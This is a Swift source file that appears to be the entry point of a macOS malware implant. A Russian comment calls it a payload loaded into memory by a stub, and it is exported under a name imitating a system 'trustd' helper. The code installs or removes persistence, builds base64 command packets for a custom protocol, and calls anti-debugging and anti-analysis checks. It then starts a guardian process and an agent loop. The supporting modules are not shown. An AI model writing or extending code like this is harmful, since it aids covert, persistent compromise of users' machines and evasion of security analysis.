import Foundation

/// Точка входа payload. Вызывается стабом после загрузки образа в память.
@_cdecl("trustd_helper_init")
public func trustdEntry() {
    let arguments = CommandLine.arguments

    if arguments.contains("--install") { Persist.install(); exit(0) }
    if arguments.contains("--uninstall") { Persist.uninstall(); exit(0) }
    if let index = arguments.firstIndex(of: "--mkcmd") {
        let body = index + 1 < arguments.count ? arguments[index + 1] : "{}"
        let packet = Protocol.build(kind: .cmd, body: Data(body.utf8))
        print(packet.base64EncodedString())
        exit(0)
    }

    AntiAnalysis.denyAttach()
    AntiAnalysis.ensureLaunchedByLaunchd()

    if arguments.contains("--guardian") { Guardian().run() }

    Log.info("\(Env.appName) bootstrap mode=\(Env.mode) bin=\(Env.binaryPath)")
    AntiAnalysis.reportAnalyzers()
    let agent = Agent()
    agent.run()
}
